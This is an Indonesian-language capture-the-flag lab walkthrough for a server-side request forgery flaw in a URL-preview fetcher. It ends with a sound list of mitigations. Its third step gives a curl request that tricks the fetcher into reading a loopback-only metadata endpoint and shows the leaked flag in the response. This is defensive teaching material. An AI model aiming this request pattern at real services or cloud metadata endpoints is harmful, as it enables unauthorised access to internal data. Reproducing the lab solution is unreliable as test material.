# Walkthrough — SSRF URL Preview

1. Start lab, catat `BASE=http://127.0.0.1:<port>`.

2. Bukti akses langsung ditolak:

   ```bash
   curl -s "$BASE/internal/metadata"
   # {"error":"Akses internal ditolak"} (403)
   ```

3. Manfaatkan fetcher:

   ```bash
   curl -s -X POST "$BASE/api/fetch" -H 'Content-Type: application/json' \
     -d '{"url":"http://127.0.0.1:<port>/internal/metadata"}'
   ```

   Respons memuat `body` berupa string JSON:

   ```json
   {"service":"metadata","environment":"lab-sandbox","host":"127.0.0.1","secret_flag":"LKS{...}"}
   ```

4. Submit flag.

# Mitigasi

- Fetcher harus memvalidasi tujuan: tolak loopback, link-local, dan rentang privat setelah
  resolusi DNS (perhatikan DNS rebinding), atau gunakan proxy egress dengan allowlist.
- Jangan memberikan header internal otomatis yang dipercaya endpoint sensitif; gunakan
  autentikasi kuat antar layanan.
- Pisahkan metadata sensitif dari layanan yang dapat dijangkau fetcher; blokir alamat metadata
  di level jaringan.
